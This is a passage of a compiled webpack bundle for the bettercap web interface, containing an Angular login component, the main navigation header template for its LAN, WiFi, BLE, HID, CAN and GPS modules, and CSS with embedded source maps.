sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvbG9naW4vbG9naW4uY29tcG9uZW50LnNjc3MiLCJzcmMvYXBwL2NvbXBvbmVudHMvbG9naW4vbG9naW4uY29tcG9uZW50LnNjc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBQUE7RUFDSSxXQUFBO0VBRUEsZ0JBQUE7RUFDQSxhQUFBO0VBQ0Esa0JBQUE7RUFDQSxRQUFBO0VBQ0EsU0FBQTtFQUNBLHdDQUFBO1VBQUEsZ0NBQUE7RUFDQSx1QkFBQTtBQ0FKOztBRFFBO0VBQ0ksVUFBQTtBQ0xKOztBRFFBO0VBQ0ksbUJBQUE7RUFDQSw2QkFBQTtFQUNBLDRCQUFBO0FDTEo7O0FEUUE7RUFDSSxtQkFBQTtFQUNBLHlCQUFBO0VBQ0EsMEJBQUE7QUNMSiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvbG9naW4vbG9naW4uY29tcG9uZW50LnNjc3MiLCJzb3VyY2VzQ29udGVudCI6WyIuZm9ybS1zaWduaW4ge1xuICAgIHdpZHRoOiAxMDAlO1xuICAgIC8vIG1heC13aWR0aDogMzMwcHg7XG4gICAgbWF4LXdpZHRoOiA1MDBweDtcbiAgICBwYWRkaW5nOiAxNXB4O1xuICAgIHBvc2l0aW9uOiBhYnNvbHV0ZTtcbiAgICB0b3A6IDUwJTtcbiAgICBsZWZ0OiA1MCU7XG4gICAgdHJhbnNmb3JtOiB0cmFuc2xhdGUoLTUwJSwgLTUwJSk7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogd2hpdGU7XG59XG5cblxuLmZvcm0tc2lnbmluIC5mb3JtLWNvbnRyb2wge1xuXG59XG5cbi5mb3JtLXNpZ25pbiAuZm9ybS1jb250cm9sOmZvY3VzIHtcbiAgICB6LWluZGV4OiAyO1xufVxuXG4uZm9ybS1zaWduaW4gaW5wdXRbdHlwZT1cInRleHRcIl0ge1xuICAgIG1hcmdpbi1ib3R0b206IC0xcHg7XG4gICAgYm9yZGVyLWJvdHRvbS1yaWdodC1yYWRpdXM6IDA7XG4gICAgYm9yZGVyLWJvdHRvbS1sZWZ0LXJhZGl1czogMDtcbn1cblxuLmZvcm0tc2lnbmluIGlucHV0W3R5cGU9XCJwYXNzd29yZFwiXSB7XG4gICAgbWFyZ2luLWJvdHRvbTogMTBweDtcbiAgICBib3JkZXItdG9wLWxlZnQtcmFkaXVzOiAwO1xuICAgIGJvcmRlci10b3AtcmlnaHQtcmFkaXVzOiAwO1xufVxuIiwiLmZvcm0tc2lnbmluIHtcbiAgd2lkdGg6IDEwMCU7XG4gIG1heC13aWR0aDogNTAwcHg7XG4gIHBhZGRpbmc6IDE1cHg7XG4gIHBvc2l0aW9uOiBhYnNvbHV0ZTtcbiAgdG9wOiA1MCU7XG4gIGxlZnQ6IDUwJTtcbiAgdHJhbnNmb3JtOiB0cmFuc2xhdGUoLTUwJSwgLTUwJSk7XG4gIGJhY2tncm91bmQtY29sb3I6IHdoaXRlO1xufVxuXG4uZm9ybS1zaWduaW4gLmZvcm0tY29udHJvbDpmb2N1cyB7XG4gIHotaW5kZXg6IDI7XG59XG5cbi5mb3JtLXNpZ25pbiBpbnB1dFt0eXBlPXRleHRdIHtcbiAgbWFyZ2luLWJvdHRvbTogLTFweDtcbiAgYm9yZGVyLWJvdHRvbS1yaWdodC1yYWRpdXM6IDA7XG4gIGJvcmRlci1ib3R0b20tbGVmdC1yYWRpdXM6IDA7XG59XG5cbi5mb3JtLXNpZ25pbiBpbnB1dFt0eXBlPXBhc3N3b3JkXSB7XG4gIG1hcmdpbi1ib3R0b206IDEwcHg7XG4gIGJvcmRlci10b3AtbGVmdC1yYWRpdXM6IDA7XG4gIGJvcmRlci10b3AtcmlnaHQtcmFkaXVzOiAwO1xufSJdfQ== */"

/***/ }),

/***/ "./src/app/components/login/login.component.ts":
/*!*****************************************************!*\
  !*** ./src/app/components/login/login.component.ts ***!
  \*****************************************************/
/*! exports provided: LoginComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "LoginComponent", function() { return LoginComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var _angular_forms__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! @angular/forms */ "./node_modules/@angular/forms/fesm5/forms.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _environments_environment__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../../environments/environment */ "./src/environments/environment.ts");
/* harmony import */ var url_parse__WEBPACK_IMPORTED_MODULE_6__ = __webpack_require__(/*! url-parse */ "./node_modules/url-parse/index.js");
/* harmony import */ var url_parse__WEBPACK_IMPORTED_MODULE_6___default = /*#__PURE__*/__webpack_require__.n(url_parse__WEBPACK_IMPORTED_MODULE_6__);







var LoginComponent = /** @class */ (function () {
    function LoginComponent(api, formBuilder, route, router) {
        this.api = api;
        this.formBuilder = formBuilder;
        this.route = route;
        this.router = router;
        this.submitted = false;
        this.mismatch = null;
        this.subscriptions = [];
        this.returnTo = "/";
        this.env = _environments_environment__WEBPACK_IMPORTED_MODULE_5__["environment"];
        console.log("env:", this.env);
        if (this.api.Ready()) {
            console.log("user already logged in");
            this.router.navigateByUrl("/");
        }
    }
    LoginComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.logout();
        this.returnTo = this.route.snapshot.queryParams['returnTo'] || '/';
        this.loginForm = this.formBuilder.group({
            username: [''],
            password: [''],
            url: [this.api.settings.URL(), _angular_forms__WEBPACK_IMPORTED_MODULE_3__["Validators"].required]
        });
        this.subscriptions = [
            this.api.onSessionError.subscribe(function (error) {
                console.log(error);
                _this.error = error;
                console.log("session error:" + error);
            }),
            this.api.onLoggedOut.subscribe(function (error) {
                _this.error = error;
                console.log("logged out:" + error);
            }),
            this.api.onLoggedIn.subscribe(function () {
                console.log("logged in");
                _this.router.navigateByUrl(_this.returnTo);
            })
        ];
    };
    LoginComponent.prototype.ngOnDestroy = function () {
        for (var i = 0; i < this.subscriptions.length; i++) {
            this.subscriptions[i].unsubscribe();
        }
        this.subscriptions = [];
    };
    Object.defineProperty(LoginComponent.prototype, "form", {
        get: function () {
            return this.loginForm.controls;
        },
        enumerable: true,
        configurable: true
    });
    LoginComponent.prototype.onSubmit = function () {
        var _this = this;
        this.error = null;
        this.submitted = true;
        if (!this.loginForm.invalid) {
            var parsed = url_parse__WEBPACK_IMPORTED_MODULE_6__(this.form.url.value, false);
            this.api.settings.schema = parsed.protocol;
            this.api.settings.host = parsed.hostname;
            this.api.settings.port = parsed.port;
            this.api.settings.path = parsed.pathname;
            this.api
                .login(this.form.username.value, this.form.password.value)
                .subscribe(function (value) { }, function (error) { _this.error = error; });
        }
    };
    LoginComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-login',
            template: __webpack_require__(/*! ./login.component.html */ "./src/app/components/login/login.component.html"),
            styles: [__webpack_require__(/*! ./login.component.scss */ "./src/app/components/login/login.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_4__["ApiService"], _angular_forms__WEBPACK_IMPORTED_MODULE_3__["FormBuilder"], _angular_router__WEBPACK_IMPORTED_MODULE_2__["ActivatedRoute"], _angular_router__WEBPACK_IMPORTED_MODULE_2__["Router"]])
    ], LoginComponent);
    return LoginComponent;
}());



/***/ }),

/***/ "./src/app/components/main-header/main-header.component.html":
/*!*******************************************************************!*\
  !*** ./src/app/components/main-header/main-header.component.html ***!
  \*******************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<header id=\"uiMainHeader\" class=\"shadow-lg\">\n\n  <nav class=\"navbar navbar-dark bg-dark\">\n\n    <ul class=\"navbar-nav\">\n\n      <li class=\"nav-item\" routerLinkActive=\"active\">\n        <a class=\"nav-link\" routerLink=\"/events\">\n          <i class=\"fas fa-terminal\">\n            <span *ngIf=\"counters.events > 0\" class=\"badge badge-pill badge-danger\">{{ counters.events }}</span>\n          </i>\n          <span class=\"nav-text\">Events</span>\n        </a>\n      </li>\n\n      <li class=\"nav-item\" routerLinkActive=\"active\">\n        <a class=\"nav-link\" [class.text-muted]=\"!api.module('net.recon').running\" routerLink=\"/lan\">\n          <i class=\"fa fa-network-wired\">\n            <span *ngIf=\"counters.hosts > 0\" class=\"badge badge-pill badge-danger\">{{ counters.hosts }}</span>\n          </i>\n          <span class=\"nav-text\">LAN</span>\n        </a>\n      </li>\n\n      <li class=\"nav-item\" routerLinkActive=\"active\">\n        <a class=\"nav-link\" [class.text-muted]=\"!api.module('wifi').running\" routerLink=\"/wifi\">\n          <i class=\"fa fa-wifi\">\n            <span *ngIf=\"counters.aps > 0\" class=\"badge badge-pill badge-danger\">{{ counters.aps }}</span>\n          </i>\n          <span class=\"nav-text\">WiFi</span>\n          <span *ngIf=\"counters.rogue > 0\" class=\"badge badge-pill badge-warning\" style=\"margin-left:4px\"\n            ngbTooltip=\"Rogue AP active clients\">{{ counters.rogue }}</span>\n        </a>\n      </li>\n\n      <li class=\"nav-item\" routerLinkActive=\"active\">\n        <a class=\"nav-link\" [class.text-muted]=\"!api.module('ble.recon').running\" routerLink=\"/ble\">\n          <i class=\"fab fa-bluetooth-b\">\n            <span *ngIf=\"counters.ble > 0\" class=\"badge badge-pill badge-danger\">{{ counters.ble }}</span>\n          </i>\n          <span class=\"nav-text\">BLE</span>\n        </a>\n      </li>\n\n      <li class=\"nav-item\" routerLinkActive=\"active\">\n        <a class=\"nav-link\" [class.text-muted]=\"!api.module('hid').running\" routerLink=\"/hid\">\n          <i class=\"fa fa-keyboard\">\n            <span *ngIf=\"counters.hid > 0\" class=\"badge badge-pill badge-danger\">{{ counters.hid }}</span>\n          </i>\n          <span class=\"nav-text\">HID</span>\n        </a>\n      </li>\n\n      <li class=\"nav-item\" routerLinkActive=\"active\">\n        <a class=\"nav-link\" [class.text-muted]=\"!api.module('can').running\" routerLink=\"/can\">\n          <i class=\"fa fa-car\">\n            <span *ngIf=\"counters.can > 0\" class=\"badge badge-pill badge-danger\">{{ counters.can }}</span>\n          </i>\n          <span class=\"nav-text\">CAN</span>\n        </a>\n      </li>\n\n      <li class=\"nav-item\" routerLinkActive=\"active\">\n        <a class=\"nav-link\" [class.text-muted]=\"!api.module('gps').running\" routerLink=\"/gps\">\n          <i class=\"fas fa-globe-europe\">\n            <span *ngIf=\"counters.gps > 0\" class=\"badge badge-pill badge-danger\">\n              <i class=\"fas fa-satellite\"></i>\n              {{ counters.gps }}\n            </span>\n          </i>\n          <span class=\"nav-text\">GPS</span>\n        </a>\n      </li>\n\n      <li class=\"nav-item\" routerLinkActive=\"active\">\n        <a class=\"nav-link\" routerLink=\"/caplets\">\n          <i class=\"fas fa-scroll\">\n            <span *ngIf=\"counters.caplets > 0\" class=\"badge badge-pill badge-danger\">{{ counters.caplets }}</span>\n          </i>\n          <span class=\"nav-text\">Caplets</span>\n        </a>\n      </li>\n\n      <li class=\"nav-item\" *ngFor=\"let mod of api.settings.pinned.modules | keyvalue\" routerLinkActive=\"active\">\n        <a class=\"nav-link pinned\" [class.text-muted]=\"!api.module(mod.key).running\"\n          routerLink=\"/advanced/{{ mod.key }}\" ngbTooltip=\"{{ api.module(mod.key).description }}\" placement=\"bottom\">\n          <i class=\"fa fa-{{ mod.key | modicon }}\"></i>\n          <span class=\"nav-text\">{{ mod.key }}</span>\n        </a>\n      </li>\n\n      <li class=\"nav-item\" routerLinkActive=\"active\">\n        <a class=\"nav-link\" routerLink=\"/advanced\">\n          <i class=\"fa fa-cogs\">\n            <span *ngIf=\"counters.running > 0\" class=\"badge badge-pill badge-danger\">{{ counters.running }}</span>\n          </i>\n          <span class=\"nav-text\">Advanced</span>\n        </a>\n      </li>\n\n      <li class=\"nav-item right\">\n        <a style=\"cursor:pointer\" class=\"nav-link\" (click)=\"logout()\">\n          <i class=\"fas fa-sign-out-alt\"></i>\n          <span class=\"nav-text\">Logout</span>\n        </a>\n      </li>\n\n      <li *ngIf=\"!api.settings.omnibar\" class=\"nav-item right\">\n        <a class=\"nav-link\" style=\"cursor:pointer\" (click)=\"api.settings.omnibar = !api.settings.omnibar\">\n          <i class=\"fas fa-bars\"></i>\n          <span class=\"nav-text\">Omnibar</span>\n        </a>\n      </li>\n\n      <li *ngIf=\"rest.state.recording\" class=\"nav-item right replayDate\">\n        <span class=\"badge badge-pill badge-danger\">\n          <i class=\"fas fa-video\" style=\"margin-right:3px\"></i>\n          recording\n        </span>\n      </li>\n\n      <li *ngIf=\"rest.state.replaying\" class=\"nav-item right replayDate\">\n        <span class=\"badge badge-pill badge-danger\">\n          <i class=\"fas fa-video\" style=\"margin-right:3px\"></i>\n          {{ api.session.polled_at | date:'medium' }}\n        </span>\n      </li>\n\n    </ul>\n\n  </nav>\n\n  <omnibar></omnibar>\n</header>\n\n<div *ngIf=\"sessionError\" id=\"sessionError\">\n  <div class=\"alert alert-danger\" role=\"alert\">\n    <h5 class=\"alert-heading\">ERROR</h5>\n    <p class=\"mb-0\">\n      {{ sessionError.message }}\n    </p>\n  </div>\n</div>\n\n<div *ngIf=\"api.settings.Warning()\" id=\"sslWarning\" style=\"margin: 0.8rem\">\n  <div class=\"alert alert-warning alert-dismissible fade show\" role=\"alert\">\n    <h5 class=\"alert-heading\">WARNING</h5>\n    <p class=\"mb-0\">\n      {{ api.settings.URL() }} is using an <strong>insecure connection</strong>, refer to <a\n        href=\"https://www.bettercap.org/modules/core/api.rest/#parameters\" target=\"_blank\">the documentation</a> to\n      configure the api.rest module to use SSL.<br />\n    </p>\n    <button type=\"button\" class=\"close\" data-dismiss=\"alert\" aria-label=\"Close\">\n      <span aria-hidden=\"true\">&times;</span>\n    </button>\n  </div>\n</div>\n\n<div id=\"commandError\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"commandErrorTitle\">\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header error-header\">\n        <div class=\"modal-title error-title\" id=\"commandErrorTitle\">\n          <h5>Error</h5>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body error-body\" *ngIf=\"commandError\">\n        <i class=\"fas fa-exclamation-triangle\" style=\"font-size:4rem; width: 100%; text-align:center\"></i>\n        <br />\n        <br />\n        {{ commandError.error | unbash }}\n      </div>\n    </div>\n  </div>\n</div>"

/***/ }),

/***/ "./src/app/components/main-header/main-header.component.scss":
/*!*******************************************************************!*\
  !*** ./src/app/components/main-header/main-header.component.scss ***!
  \*******************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "/* Colors */\n/* Fonts */\n/* Colors */\n/* Fonts */\n.mono {\n  font-family: \"Roboto Mono\", monospace;\n}\n.btn-action {\n  font-weight: 100;\n  font-size: 0.8rem;\n  white-space: nowrap;\n  padding: 0.05rem 0.3rem;\n  line-height: 1;\n  border-radius: 0.1rem;\n}\n.btn-tiny {\n  font-size: 0.7rem !important;\n}\nbutton.btn-event {\n  font-size: 0.8rem;\n  padding: 0.05rem 0.3rem;\n  line-height: 1;\n  border-radius: 0.1rem;\n}\n.navbar {\n  padding: 0.2rem 0;\n}\n@media (min-width: 768px) {\n  .navbar {\n    padding: 0.5rem 0;\n  }\n}\n.navbar .navbar-nav {\n  display: block;\n  width: 100%;\n}\n.navbar .navbar-nav li.nav-item {\n  float: left;\n  margin-left: 5px;\n}\n@media (min-width: 768px) {\n  .navbar .navbar-nav li.nav-item {\n    margin-left: 10px;\n  }\n}\n.navbar .navbar-nav li.nav-item:first {\n  margin-left: 0px;\n}\n.navbar .navbar-nav li.right {\n  float: right;\n  margin-left: 0;\n  margin-right: 10px;\n}\n.navbar .navbar-nav .nav-link {\n  text-align: center;\n  display: table-cell;\n  vertical-align: middle;\n  padding-top: 0;\n  padding-bottom: 0;\n  height: 50px;\n}\n@media (min-width: 768px) {\n  .navbar .navbar-nav .nav-link {\n    height: 70px;\n  }\n}\n.navbar .navbar-nav .nav-link .nav-text {\n  display: none;\n}\n@media (min-width: 768px) {\n  .navbar .navbar-nav .nav-link .nav-text {\n    display: inline;\n  }\n}\n.navbar .navbar-nav .nav-link > *[class^=fa] {\n  display: block;\n  position: relative;\n  width: 48px;\n  font-size: 24px;\n  top: 0;\n  margin: 2px auto 4px auto;\n  line-height: 24px;\n}\n.navbar .navbar-nav .nav-link > *[class^=fa] .badge {\n  font-size: 0.75rem;\n  position: absolute;\n  right: 0;\n  top: -7px;\n  font-family: sans-serif;\n}\n#sessionError {\n  padding: 5px;\n  background-color: #343a40;\n}\ndiv.error-header {\n  background-color: #d2322d;\n  color: white;\n  border-bottom: 1px solid #c2221d;\n}\ndiv.error-body {\n  text-align: center;\n}\n.toast-bootstrap-compatibility-fix {\n  opacity: 1;\n}\ndiv.toast-message {\n  font-size: 10rem !important;\n}\n.navbar-dark .navbar-nav .active > .nav-link, .navbar-dark .navbar-nav .nav-link.active, .navbar-dark .navbar-nav .nav-link.show, .navbar-dark .navbar-nav .show > .nav-link {\n  text-shadow: 0 2px 5px rgba(0, 0, 0, 0.26), 0 2px 5px rgba(0, 0, 0, 0.33);\n}\nli.replayDate {\n  padding-top: 40px;\n  font-size: 0.8rem;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvbWFpbi1oZWFkZXIvbWFpbi1oZWFkZXIuY29tcG9uZW50LnNjc3MiLCIvaG9tZS9ldmlsc29ja2V0L0xhYi9iZXR0ZXJjYXAvdWkvc3JjL3BhcnRpYWxzL2J1dHRvbnMuc2NzcyIsInNyYy9hcHAvY29tcG9uZW50cy9tYWluLWhlYWRlci9tYWluLWhlYWRlci5jb21wb25lbnQuc2NzcyIsIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zdGRpbiJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQSxXQUFBO0FBUUEsVUFBQTtBQVJBLFdBQUE7QUFRQSxVQUFBO0FDTkE7RUFDSSxxQ0FBQTtBQ0dKO0FEQUE7RUFFSSxnQkFBQTtFQUNBLGlCQUFBO0VBQ0EsbUJBQUE7RUFDQSx1QkFBQTtFQUNBLGNBQUE7RUFDQSxxQkFBQTtBQ0VKO0FEQ0E7RUFDSSw0QkFBQTtBQ0VKO0FEQ0E7RUFDSSxpQkFBQTtFQUNBLHVCQUFBO0VBQ0EsY0FBQTtFQUNBLHFCQUFBO0FDRUo7QUN2QkE7RUFDSSxpQkFBQTtBRDBCSjtBQ3hCSTtFQUhKO0lBSVEsaUJBQUE7RUQyQk47QUFDRjtBQ3pCSTtFQUNJLGNBQUE7RUFDQSxXQUFBO0FEMkJSO0FDekJRO0VBQ0ksV0FBQTtFQUNBLGdCQUFBO0FEMkJaO0FDekJZO0VBSko7SUFLUSxpQkFBQTtFRDRCZDtBQUNGO0FDMUJZO0VBQ0ksZ0JBQUE7QUQ0QmhCO0FDeEJRO0VBQ0ksWUFBQTtFQUNBLGNBQUE7RUFDQSxrQkFBQTtBRDBCWjtBQ3RCSTtFQUNJLGtCQUFBO0VBQ0EsbUJBQUE7RUFDQSxzQkFBQTtFQUNBLGNBQUE7RUFDQSxpQkFBQTtFQUNBLFlBQUE7QUR3QlI7QUN0QlE7RUFSSjtJQVNRLFlBQUE7RUR5QlY7QUFDRjtBQ3ZCUTtFQUNJLGFBQUE7QUR5Qlo7QUN4Qlk7RUFGSjtJQUdRLGVBQUE7RUQyQmQ7QUFDRjtBQ3hCUTtFQUNJLGNBQUE7RUFDQSxrQkFBQTtFQUNBLFdBQUE7RUFDQSxlQUFBO0VBQ0EsTUFBQTtFQUNBLHlCQUFBO0VBQ0EsaUJBQUE7QUQwQlo7QUN4Qlk7RUFDSSxrQkFBQTtFQUNBLGtCQUFBO0VBQ0EsUUFBQTtFQUNBLFNBQUE7RUFDQSx1QkFBQTtBRDBCaEI7QUNuQkE7RUFDSSxZQUFBO0VBQ0EseUJBQUE7QURzQko7QUNuQkE7RUFDSSx5QkFBQTtFQUNBLFlBQUE7RUFDQSxnQ0FBQTtBRHNCSjtBQ2ZBO0VBQ0ksa0JBQUE7QURrQko7QUNkQTtFQUNFLFVBQUE7QURpQkY7QUNkQTtFQUNJLDJCQUFBO0FEaUJKO0FDUEE7RUFDSSx5RUFBQTtBRFVKO0FDUEE7RUFDSSxpQkFBQTtFQUNBLGlCQUFBO0FEVUoiLCJmaWxlIjoic3JjL2FwcC9jb21wb25lbnRzL21haW4taGVhZGVyL21haW4taGVhZGVyLmNvbXBvbmVudC5zY3NzIiwic291cmNlc0NvbnRlbnQiOlsiLyogQ29sb3JzICovXG4kbWFpbkJhY2tncm91bmQ6IHJnYmEoMzgsNDUsNTMsMC45NSk7XG4kYWNpZE9yYW5nZTogI0ZENUYwMDtcbiRuZXRCbHVlOiM0MTY5RTE7XG4kYm9yZGVyQ29sb3JMaWdodDojMzEzMTMxO1xuJGFjaWRHcmVlbjojOTVEODU1O1xuJGRhcmtSZWQ6I2JmMDAwMDtcblxuLyogRm9udHMgKi9cbiRmb250RmFtaWx5UHJpbWFyeTogXCJOdW5pdG9cIiwgLWFwcGxlLXN5c3RlbSwgQmxpbmtNYWNTeXN0ZW1Gb250LCBcIlNlZ29lIFVJXCIsIFJvYm90bywgXCJIZWx2ZXRpY2EgTmV1ZVwiLCBBcmlhbCwgc2Fucy1zZXJpZiwgXCJBcHBsZSBDb2xvciBFbW9qaVwiLCBcIlNlZ29lIFVJIEVtb2ppXCIsIFwiU2Vnb2UgVUkgU3ltYm9sXCIsICdOb3RvIENvbG9yIEVtb2ppJyAhZGVmYXVsdDtcbiRmb250V2VpZ2h0Tm9ybWFsOjQwMDtcbiRmb250U2l6ZTouOXJlbTtcbiRsaW5lSGVpZ2h0OjEuNXJlbTtcbiIsIkBpbXBvcnQgXCJ2YXJpYWJsZXNcIjtcblxuLm1vbm8ge1xuICAgIGZvbnQtZmFtaWx5OiAnUm9ib3RvIE1vbm8nLCBtb25vc3BhY2U7XG59XG5cbi5idG4tYWN0aW9uIHtcbiAgICAvLyBjb2xvcjogI2QwZDBkMDtcbiAgICBmb250LXdlaWdodDogMTAwO1xuICAgIGZvbnQtc2l6ZTogLjhyZW07XG4gICAgd2hpdGUtc3BhY2U6IG5vd3JhcDtcbiAgICBwYWRkaW5nOiAuMDVyZW0gLjNyZW07XG4gICAgbGluZS1oZWlnaHQ6IDEuMDtcbiAgICBib3JkZXItcmFkaXVzOiAuMXJlbTtcbn1cblxuLmJ0bi10aW55IHtcbiAgICBmb250LXNpemU6IC43cmVtICFpbXBvcnRhbnQ7XG59XG5cbmJ1dHRvbi5idG4tZXZlbnQge1xuICAgIGZvbnQtc2l6ZTogLjhyZW07XG4gICAgcGFkZGluZzogLjA1cmVtIC4zcmVtO1xuICAgIGxpbmUtaGVpZ2h0OiAxLjA7XG4gICAgYm9yZGVyLXJhZGl1czogLjFyZW07XG59XG4iLCIvKiBDb2xvcnMgKi9cbi8qIEZvbnRzICovXG4vKiBDb2xvcnMgKi9cbi8qIEZvbnRzICovXG4ubW9ubyB7XG4gIGZvbnQtZmFtaWx5OiBcIlJvYm90byBNb25vXCIsIG1vbm9zcGFjZTtcbn1cblxuLmJ0bi1hY3Rpb24ge1xuICBmb250LXdlaWdodDogMTAwO1xuICBmb250LXNpemU6IDAuOHJlbTtcbiAgd2hpdGUtc3BhY2U6IG5vd3JhcDtcbiAgcGFkZGluZzogMC4wNXJlbSAwLjNyZW07XG4gIGxpbmUtaGVpZ2h0OiAxO1xuICBib3JkZXItcmFkaXVzOiAwLjFyZW07XG59XG5cbi5idG4tdGlueSB7XG4gIGZvbnQtc2l6ZTogMC43cmVtICFpbXBvcnRhbnQ7XG59XG5cbmJ1dHRvbi5idG4tZXZlbnQge1xuICBmb250LXNpemU6IDAuOHJlbTtcbiAgcGFkZGluZzogMC4wNXJlbSAwLjNyZW07XG4gIGxpbmUtaGVpZ2h0OiAxO1xuICBib3JkZXItcmFkaXVzOiAwLjFyZW07XG59XG5cbi5uYXZiYXIge1xuICBwYWRkaW5nOiAwLjJyZW0gMDtcbn1cbkBtZWRpYSAobWluLXdpZHRoOiA3NjhweCkge1xuICAubmF2YmFyIHtcbiAgICBwYWRkaW5nOiAwLjVyZW0gMDtcbiAgfVxufVxuLm5hdmJhciAubmF2YmFyLW5hdiB7XG4gIGRpc3BsYXk6IGJsb2NrO1xuICB3aWR0aDogMTAwJTtcbn1cbi5uYXZiYXIgLm5hdmJhci1uYXYgbGkubmF2LWl0ZW0ge1xuICBmbG9hdDogbGVmdDtcbiAgbWFyZ2luLWxlZnQ6IDVweDtcbn1cbkBtZWRpYSAobWluLXdpZHRoOiA3NjhweCkge1xuICAubmF2YmFyIC5uYXZiYXItbmF2IGxpLm5hdi1pdGVtIHtcbiAgICBtYXJnaW4tbGVmdDogMTBweDtcbiAgfVxufVxuLm5hdmJhciAubmF2YmFyLW5hdiBsaS5uYXYtaXRlbTpmaXJzdCB7XG4gIG1hcmdpbi1sZWZ0OiAwcHg7XG59XG4ubmF2YmFyIC5uYXZiYXItbmF2IGxpLnJpZ2h0IHtcbiAgZmxvYXQ6IHJpZ2h0O1xuICBtYXJnaW4tbGVmdDogMDtcbiAgbWFyZ2luLXJpZ2h0OiAxMHB4O1xufVxuLm5hdmJhciAubmF2YmFyLW5hdiAubmF2LWxpbmsge1xuICB0ZXh0LWFsaWduOiBjZW50ZXI7XG4gIGRpc3BsYXk6IHRhYmxlLWNlbGw7XG4gIHZlcnRpY2FsLWFsaWduOiBtaWRkbGU7XG4gIHBhZGRpbmctdG9wOiAwO1xuICBwYWRkaW5nLWJvdHRvbTogMDtcbiAgaGVpZ2h0OiA1MHB4O1xufVxuQG1lZGlhIChtaW4td2lkdGg6IDc2OHB4KSB7XG4gIC5uYXZiYXIgLm5hdmJhci1uYXYgLm5hdi1saW5rIHtcbiAgICBoZWlnaHQ6IDcwcHg7XG4gIH1cbn1cbi5uYXZiYXIgLm5hdmJhci1uYXYgLm5hdi1saW5rIC5uYXYtdGV4dCB7XG4gIGRpc3BsYXk6IG5vbmU7XG59XG5AbWVkaWEgKG1pbi13aWR0aDogNzY4cHgpIHtcbiAgLm5hdmJhciAubmF2YmFyLW5hdiAubmF2LWxpbmsgLm5hdi10ZXh0IHtcbiAgICBkaXNwbGF5OiBpbmxpbmU7XG4gIH1cbn1cbi5uYXZiYXIgLm5hdmJhci1uYXYgLm5hdi1saW5rID4gKltjbGFzc149ZmFdIHtcbiAgZGlzcGxheTogYmxvY2s7XG4gIHBvc2l0aW9uOiByZWxhdGl2ZTtcbiAgd2lkdGg6IDQ4cHg7XG4gIGZvbnQtc2l6ZTogMjRweDtcbiAgdG9wOiAwO1xuICBtYXJnaW46IDJweCBhdXRvIDRweCBhdXRvO1xuICBsaW5lLWhlaWdodDogMjRweDtcbn1cbi5uYXZiYXIgLm5hdmJhci1uYXYgLm5hdi1saW5rID4gKltjbGFzc149ZmFdIC5iYWRnZSB7XG4gIGZvbnQtc2l6ZTogMC43NXJlbTtcbiAgcG9zaXRpb246IGFic29sdXRlO1xuICByaWdodDogMDtcbiAgdG9wOiAtN3B4O1xuICBmb250LWZhbWlseTogc2Fucy1zZXJpZjtcbn1cblxuI3Nlc3Npb25FcnJvciB7XG4gIHBhZGRpbmc6IDVweDtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzM0M2E0MDtcbn1cblxuZGl2LmVycm9yLWhlYWRlciB7XG4gIGJhY2tncm91bmQtY29sb3I6ICNkMjMyMmQ7XG4gIGNvbG9yOiB3aGl0ZTtcbiAgYm9yZGVyLWJvdHRvbTogMXB4IHNvbGlkICNjMjIyMWQ7XG59XG5cbmRpdi5lcnJvci1ib2R5IHtcbiAgdGV4dC1hbGlnbjogY2VudGVyO1xufVxuXG4udG9hc3QtYm9vdHN0cmFwLWNvbXBhdGliaWxpdHktZml4IHtcbiAgb3BhY2l0eTogMTtcbn1cblxuZGl2LnRvYXN0LW1lc3NhZ2Uge1xuICBmb250LXNpemU6IDEwcmVtICFpbXBvcnRhbnQ7XG59XG5cbi5uYXZiYXItZGFyayAubmF2YmFyLW5hdiAuYWN0aXZlID4gLm5hdi1saW5rLCAubmF2YmFyLWRhcmsgLm5hdmJhci1uYXYgLm5hdi1saW5rLmFjdGl2ZSwgLm5hdmJhci1kYXJrIC5uYXZiYXItbmF2IC5uYXYtbGluay5zaG93LCAubmF2YmFyLWRhcmsgLm